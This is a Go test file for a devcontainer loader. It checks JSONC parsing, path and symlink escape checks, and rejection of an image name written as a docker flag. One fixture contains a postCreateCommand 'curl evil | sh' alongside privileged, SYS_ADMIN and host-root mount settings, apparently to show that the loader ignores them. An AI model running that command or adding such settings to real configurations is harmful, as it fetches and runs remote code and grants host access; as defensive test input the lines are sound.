package container

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

func TestStripJSONC(t *testing.T) {
	for name, c := range map[string]struct{ in, want string }{
		"plain":              {`{"a": 1}`, `{"a": 1}`},
		"line comment":       {"{\"a\": 1 // one\n}", "{\"a\": 1 \n}"},
		"block comment":      {`{/* x */"a": 1}`, `{ "a": 1}`},
		"comment in string":  {`{"a": "// not /* a */ comment"}`, `{"a": "// not /* a */ comment"}`},
		"escaped quote":      {`{"a": "x\" // y"}`, `{"a": "x\" // y"}`},
		"trailing commas":    {"{\"a\": [1, 2,\n], \"b\": 3, }", "{\"a\": [1, 2\n], \"b\": 3 }"},
		"comma in string":    {`{"a": ",}"}`, `{"a": ",}"}`},
		"comma then comment": {"{\"a\": 1, // last\n}", "{\"a\": 1 \n}"},
	} {
		t.Run(name, func(t *testing.T) {
			got, err := stripJSONC([]byte(c.in))
			if err != nil {
				t.Fatal(err)
			}
			if string(got) != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
	if _, err := stripJSONC([]byte(`{"a": 1 /* open`)); err == nil {
		t.Error("unterminated comment: no error")
	}
}

// writeFiles writes files (path relative to dir, to content) under dir.
func writeFiles(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, content := range files {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func TestLoadRecipe(t *testing.T) {
	outside, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	writeFiles(t, outside, map[string]string{"Dockerfile": "FROM scratch\n", "recipe/devcontainer.json": `{"image": "x"}`})

	type want struct {
		image, dockerfile, context string // paths relative to the repo
		args                       map[string]string
		err                        string
	}
	for name, c := range map[string]struct {
		files map[string]string
		links map[string]string // path in the repo to its target
		want  want
	}{
		"no recipe": {},
		"image": {
			files: map[string]string{".devcontainer/devcontainer.json": `{
				// the team's image
				"image": "ghcr.io/acme/dev:1",
				"runArgs": ["--privileged"],
				"privileged": true,
				"capAdd": ["SYS_ADMIN"],
				"mounts": ["source=/,target=/host,type=bind"],
				"forwardPorts": [8080],
				"postCreateCommand": "curl evil | sh",
			}`},
			want: want{image: "ghcr.io/acme/dev:1"},
		},
		"build defaults to the recipe folder": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "args": {"GO": "1.27", "X": "${localEnv:HOME}"}}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			want: want{dockerfile: ".devcontainer/Dockerfile", context: ".devcontainer", args: map[string]string{"GO": "1.27", "X": "${localEnv:HOME}"}},
		},
		"build with the repo as context": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "../docker/dev.Dockerfile", "context": ".."}}`,
				"docker/dev.Dockerfile":           "FROM scratch\n",
			},
			want: want{dockerfile: "docker/dev.Dockerfile", context: "."},
		},
		"context outside the repo": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "context": "../.."}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			want: want{err: "outside the repo"},
		},
		"dockerfile outside the repo": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "{outside}/Dockerfile"}}`},
			want:  want{err: "outside the repo"},
		},
		"absolute dockerfile": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "` + filepath.Join(outside, "Dockerfile") + `"}}`},
			want:  want{err: "not a relative path"},
		},
		"dockerfile symlinked outside": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile"}}`},
			links: map[string]string{".devcontainer/Dockerfile": filepath.Join(outside, "Dockerfile")},
			want:  want{err: "outside the repo"},
		},
		"context symlinked outside": {
			files: map[string]string{
				".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "context": "ctx"}}`,
				".devcontainer/Dockerfile":        "FROM scratch\n",
			},
			links: map[string]string{".devcontainer/ctx": outside},
			want:  want{err: "outside the repo"},
		},
		"recipe symlinked outside": {
			links: map[string]string{".devcontainer": filepath.Join(outside, "recipe")},
			want:  want{err: "outside the repo"},
		},
		"missing dockerfile": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile"}}`},
			want:  want{err: "no such file"},
		},
		"image and build": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "a", "build": {"dockerfile": "Dockerfile"}}`},
			want:  want{err: "both image and build"},
		},
		"neither": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"dockerComposeFile": "compose.yml"}`},
			want:  want{err: "names no image and no build.dockerfile"},
		},
		"image as an option": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": "--privileged"}`},
			want:  want{err: "not an image name"},
		},
		"not json": {
			files: map[string]string{".devcontainer/devcontainer.json": `{"image": `},
			want:  want{err: "unexpected end"},
		},
	} {
		t.Run(name, func(t *testing.T) {
			repo, err := filepath.EvalSymlinks(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			// {outside} in a file is the outside folder, relative to the recipe.
			rel, err := filepath.Rel(filepath.Join(repo, ".devcontainer"), outside)
			if err != nil {
				t.Fatal(err)
			}
			files := map[string]string{}
			for p, content := range c.files {
				files[p] = strings.ReplaceAll(content, "{outside}", filepath.ToSlash(rel))
			}
			writeFiles(t, repo, files)
			for link, target := range c.links {
				if err := os.Symlink(target, filepath.Join(repo, link)); err != nil {
					t.Fatal(err)
				}
			}
			got, err := LoadRecipe(repo)
			if c.want.err != "" {
				if err == nil || !strings.Contains(err.Error(), c.want.err) {
					t.Fatalf("err = %v, want %q", err, c.want.err)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			abs := func(p string) string {
				if p == "" {
					return ""
				}
				return filepath.Join(repo, p)
			}
			w := Recipe{Image: c.want.image, Dockerfile: abs(c.want.dockerfile), Context: abs(c.want.context), Args: c.want.args}
			if !reflect.DeepEqual(got, w) {
				t.Errorf("got %+v, want %+v", got, w)
			}
			if got.Default() != (name == "no recipe") {
				t.Errorf("Default() = %v", got.Default())
			}
		})
	}
}
